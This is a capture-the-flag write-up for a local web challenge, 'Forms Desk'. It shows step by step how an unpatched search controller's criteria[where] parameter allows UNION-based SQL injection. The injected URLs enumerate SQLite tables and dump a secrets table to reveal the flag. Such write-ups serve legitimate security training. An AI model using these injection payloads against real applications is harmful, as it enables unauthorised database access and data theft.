# Forms Desk Writeup

*web: medium*

## 1. Initial Recon & Dashboard

We have a login form at `http://localhost:8083/?r=login`. After logging in with `user=desk&pass=desk` and properly saving the session cookie, we get into `forms-desk` / `element console` as `operator #1`.

![login required](screenshots/01-login-required.png)

![dashboard](screenshots/02-dashboard.png)

The dashboard has two cards:

- **Element index**: "The hardened controller: raw string criteria are dropped before the query is built."
- **Element search**: "The search controller. It accepts the same query surface as the index."

The search page also shows an `unpatched` badge. This hints that both controllers take the same `criteria` parameter, but the unpatched `search` controller accepts raw string criteria that the hardened `index` one drops.

## 2. Finding the Query Surface & Injection

Fuzzing generic parameter names and `?r=search&id=1` gave nothing. The shared parameter is `criteria`.

Tried `?r=search&criteria=1` in the URL bar and got:

```
criteria must be an array
```

![criteria must be an array](screenshots/03-criteria-error.png)

So `criteria` is a PHP array. Nested rule object shapes and scalar strings didn't work, but an associative map with a `where` key did:

```
http://localhost:8083/?r=search&criteria[where]=id=1
```

returned 1 result (`Vault access request`).

![search with where=id=1](screenshots/04-search-where.png)

Testing boolean logic:

```
http://localhost:8083/?r=search&criteria[where]=1=2
```

returned 0 results, while `1' OR '1'='1` gave a `query error` row — meaning the raw value goes straight into the SQL `WHERE` clause without string wrapping.

The table has 3 columns (`ID`, `TITLE`, `STATUS`), so:

```
http://localhost:8083/?r=search&criteria[where]=1=2 UNION SELECT 1,2,3
```

reflected `1 | 2 | 3`. UNION SQLi confirmed.

![union select 1,2,3](screenshots/05-union.png)

## 3. Schema Enumeration & Flag

Backend is SQLite, so dumped `sqlite_master` in the URL:

```
http://localhost:8083/?r=search&criteria[where]=1=2 UNION SELECT 1,name,sql FROM sqlite_master WHERE type='table'
```

Tables:

- `entries(id INTEGER PRIMARY KEY, title TEXT, status TEXT)`
- `secrets(name TEXT PRIMARY KEY, value TEXT)`
- `users(id INTEGER PRIMARY KEY, name TEXT, password_hash TEXT)`

Dumped the `secrets` table:

```
http://localhost:8083/?r=search&criteria[where]=1=2 UNION SELECT 1,name,value FROM secrets
```

Got the flag from the `secrets` table.

![flag from secrets table](screenshots/06-flag.png)

```
rectf26{th3_f1x_th4t_m1ss3d_0n3_c0ntr0ll3r}
```
